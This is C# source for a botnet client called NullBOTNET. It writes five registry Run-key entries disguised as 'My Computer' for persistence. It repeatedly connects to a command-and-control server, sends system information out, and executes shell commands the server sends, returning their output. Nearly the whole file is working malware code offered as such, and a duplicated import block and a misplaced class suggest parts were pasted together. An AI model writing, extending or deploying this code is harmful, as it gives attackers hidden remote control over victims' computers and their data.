using Microsoft.Win32;
using System.Diagnostics;
using System;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.IO;
using NullBOTNET.Config;

using Microsoft.Win32;
using System;
using System.Diagnostics;
using System.IO;

class Persistence
{
    static void Main()
    {
        string appName = "My Computer"; 
        string exePath = Process.GetCurrentProcess().MainModule.FileName;

        for (int i = 0; i < 5; i++)
        {
            RegistryKey key = Registry.CurrentUser.CreateSubKey($@"Software\Microsoft\Windows\CurrentVersion\Run");
            key.SetValue($"{appName}_{i}", exePath);
            key.Close();
        }
    }
}

namespace NullBOTNET.Core
{
    public class Client
    {
        private TcpClient _tcpClient;
        private NetworkStream _stream;
        private CancellationTokenSource _cancellationTokenSource;

        public async Task Start()
        {
            _cancellationTokenSource = new CancellationTokenSource();

            while (!_cancellationTokenSource.IsCancellationRequested)
            {
                try
                {
                    _tcpClient = new TcpClient();
                    await _tcpClient.ConnectAsync(BotConfig.C2_IP, BotConfig.C2_PORT);
                    _stream = _tcpClient.GetStream();

                    string systemInfo = CommandProcessor.GetSystemInfo();
                    byte[] infoBytes = Encoding.UTF8.GetBytes(systemInfo + "<EOF>");
                    await _stream.WriteAsync(infoBytes, 0, infoBytes.Length);

                    await ListenForCommands();
                }
                catch (SocketException ex)
                {
                    await Task.Delay(BotConfig.RECONNECT_DELAY_MS);
                }
                catch (Exception ex)
                {
                    await Task.Delay(BotConfig.RECONNECT_DELAY_MS);
                }
                finally
                {
                    _stream?.Close();
                    _tcpClient?.Close();
                }
            }
        }

        private async Task ListenForCommands()
        {
            byte[] buffer = new byte[4096];
            StringBuilder commandBuilder = new StringBuilder();

            while (_tcpClient.Connected && !_cancellationTokenSource.IsCancellationRequested)
            {
                try
                {
                    int bytesRead = await _stream.ReadAsync(buffer, 0, buffer.Length, _cancellationTokenSource.Token);
                    if (bytesRead == 0)
                    {
                        break;
                    }

                    string receivedData = Encoding.UTF8.GetString(buffer, 0, bytesRead);
                    commandBuilder.Append(receivedData);

                    if (commandBuilder.ToString().Contains("<EOF>"))
                    {
                        string fullCommand = commandBuilder.ToString().Replace("<EOF>", "").Trim();
                        commandBuilder.Clear();

                        string response = "No response.";

                        if (fullCommand.StartsWith("shell "))
                        {
                            string cmd = fullCommand.Substring("shell ".Length);
                            response = CommandProcessor.ExecuteShellCommand(cmd);
                        }
                        else if (fullCommand.Equals("info", StringComparison.OrdinalIgnoreCase))
                        {
                            response = CommandProcessor.GetSystemInfo();
                        }
                        else if (fullCommand.Equals("exit", StringComparison.OrdinalIgnoreCase))
                        {
                            _cancellationTokenSource.Cancel();
                            break;
                        }
                        else
                        {
                            response = $"Unknown command: {fullCommand}";
                        }

                        byte[] responseBytes = Encoding.UTF8.GetBytes(response + "<EOF>");
                        await _stream.WriteAsync(responseBytes, 0, responseBytes.Length);
                    }
                }
                catch (IOException ex) when (ex.InnerException is SocketException se && se.SocketErrorCode == SocketError.ConnectionReset)
                {
                    break;
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch (Exception ex)
                {
                    break;
                }
            }
        }

        public void Stop()
        {
            _cancellationTokenSource?.Cancel();
            _stream?.Close();
            _tcpClient?.Close();
        }
    }
}